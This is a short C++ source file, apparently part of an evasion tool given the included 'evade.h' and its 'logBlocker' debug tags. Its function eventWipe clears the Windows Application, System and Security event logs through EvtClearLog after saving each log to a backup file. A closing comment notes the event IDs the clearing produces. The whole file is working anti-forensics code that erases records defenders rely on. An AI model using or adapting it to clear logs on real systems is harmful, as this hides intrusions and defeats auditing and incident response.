#include <Windows.h>
#include <winevt.h>
#include <iostream>
#include <string>
#include "evade.h"

#pragma comment(lib, "wevtapi.lib") //for windows function

void eventWipe() {
    LPCWSTR logName1 = L"Application";
    LPCWSTR logName2 = L"System";
    LPCWSTR logName3 = L"Security";

    LPCWSTR backupPath1 =
        L"C:\\EventLogBackups\\Application_b4_clear.evtx";
    LPCWSTR backupPath2 =
        L"C:\\EventLogBackups\\System_b4_clear.evtx";
    LPCWSTR backupPath3 =
        L"C:\\EventLogBackups\\Security_b4_clear.evtx";


    if (EvtClearLog(NULL, logName1, backupPath1, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared Application Log\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear Application Log\n");
    }

    if (EvtClearLog(NULL, logName2, backupPath2, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared System Log\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear System Log\n");
    }

    if (EvtClearLog(NULL, logName3, backupPath3, 0)) {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Successfully cleared Security Log\n");
    } else {
        OutputDebugStringW(L"[KD - HARMDS -> logBlocker] Failed to clear Security Log\n");
    }
    return;
}

// fyi this script will generate event IDs 104 and 1102.